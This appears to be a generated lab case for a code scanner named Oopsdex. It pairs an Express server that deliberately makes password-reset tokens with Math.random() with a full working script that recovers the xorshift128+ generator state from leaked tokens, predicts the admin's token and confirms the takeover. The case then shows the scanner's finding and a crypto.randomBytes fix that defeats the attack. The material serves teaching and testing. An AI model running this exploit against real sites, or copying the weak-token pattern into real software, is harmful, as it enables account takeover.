# JavaScript makes a password or token with Math.random

Tested on 2026-12-24 with Node.js 22.24.0, npm 10.9.9, express 5.3.0, react 19.3.1, react-dom 19.3.1, @electric-sql/pglite 0.6.4, webpack 5.114.2.
Written by `labs/run.sh`. Don't edit this file, change the case instead.

## 1. The unsafe code
````sh
write server.js <<'E'
import crypto from 'node:crypto';
import express from 'express';

const app = express();
const tokens = new Map();
app.get('/forgot-password', (req, res) => {
  const resetToken = Math.random();
  tokens.set(String(resetToken), req.query.user);
  // The token goes to the user by email. An attacker only sees their own.
  res.send(req.query.user === 'eve' ? String(resetToken) : 'We sent you an email');
});
app.get('/reset', (req, res) => res.send(`New password for: ${tokens.get(req.query.token)}`));
app.listen(process.env.PORT);
E
# Calculates the next number of Math.random from the last ones. Node.js uses the
# algorithm xorshift128+, and gives out each group of 64 numbers backwards.
write attack.js <<'E'
const M = (1n << 64n) - 1n;
const site = `http://127.0.0.1:${process.env.PORT}`;
const page = async (path) => (await fetch(site + path)).text();

// Each bit of the state is a mix (XOR) of the 128 bits at the start, so it is a set of bits.
const start = () => [0, 64].map((from) => Array.from({ length: 64 }, (_, i) => 1n << BigInt(from + i)));
const xor = (a, b) => a.map((x, i) => x ^ b[i]);
const left = (a, n) => a.map((_, i) => (i >= n ? a[i - n] : 0n));
const right = (a, n) => a.map((_, i) => (i + n < 64 ? a[i + n] : 0n));
const step = ([s0, s1]) => {
  let x = s0;
  x = xor(x, left(x, 23));
  x = xor(x, right(x, 17));
  x = xor(x, s1);
  x = xor(x, right(s1, 26));
  return [s1, x];
};
const next = ([s0, s1]) => {
  let x = s0;
  x ^= (x << 23n) & M; x ^= x >> 17n; x ^= s1; x ^= s1 >> 26n;
  return [s1, x];
};
// The first 52 bits of the state are the number.
const bits = (number) => BigInt(Math.floor(number * 2 ** 52));
const number = (s0) => Number(s0 >> 12n) / 2 ** 52;

// solve finds the state before these numbers, or nothing if they don't fit.
function solve(numbers) {
  const rows = [];
  let state = start();
  for (const seen of numbers) {
    state = step(state);
    for (let i = 0; i < 52; i++) {
      let row = state[0][i + 12] | (((bits(seen) >> BigInt(i)) & 1n) << 128n);
      for (const [bit, other] of rows) if ((row >> bit) & 1n) row ^= other;
      if (row === 0n) continue;
      const coefficients = row & ((1n << 128n) - 1n);
      if (coefficients === 0n) return;
      const bit = BigInt(coefficients.toString(2).length - 1);
      for (const r of rows) if ((r[1] >> bit) & 1n) r[1] ^= row;
      rows.push([bit, row]);
    }
  }
  if (rows.length < 128) return;
  let all = 0n;
  for (const [bit, row] of rows) all |= ((row >> 128n) & 1n) << bit;
  return [all & M, all >> 64n];
}

const mine = [];
for (let i = 0; i < 100; i++) mine.push(await page('/forgot-password?user=eve'));
await page('/forgot-password?user=admin');

// Five of our numbers from the same group are enough to calculate all that come later.
const numbers = mine.map(Number);
if (numbers.some(Number.isNaN)) throw new Error('These tokens do not come from Math.random');
let state;
for (let i = 0; !state; i++) state = solve(numbers.slice(i, i + 5).reverse());
for (let n = 0; n < 300; n++) {
  const guess = number(state[0]);
  state = next(state);
  if (numbers.includes(guess)) continue;
  const answer = await page(`/reset?token=${guess}`);
  if (answer.includes('admin')) {
    console.log(`Calculated: ${guess}\n${answer}`);
    break;
  }
}
E
````

## 2. Attack it
````sh
serve node server.js
node attack.js | shows 'New password for: admin'
````

The attack works:
````text
Calculated: 0.1970443183265027
New password for: admin
````

## 3. What Oopsdex finds
````text
server.js:7
  const resetToken = Math.random();
````

## 4. The safe code
````sh
sed -i "s/Math.random()/crypto.randomBytes(32).toString('hex')/" server.js
````

## 5. Attack it again
The attack fails, the app still works, and Oopsdex no longer reports the code:
````text
file:///app/attack.js:56
if (numbers.some(Number.isNaN)) throw new Error('These tokens do not come from Math.random');
                                      ^
Error: These tokens do not come from Math.random
    at file:///app/attack.js:56:39
    at process.processTicksAndRejections (node:internal/process/task_queues:103:5)
Node.js v22.24.0
````
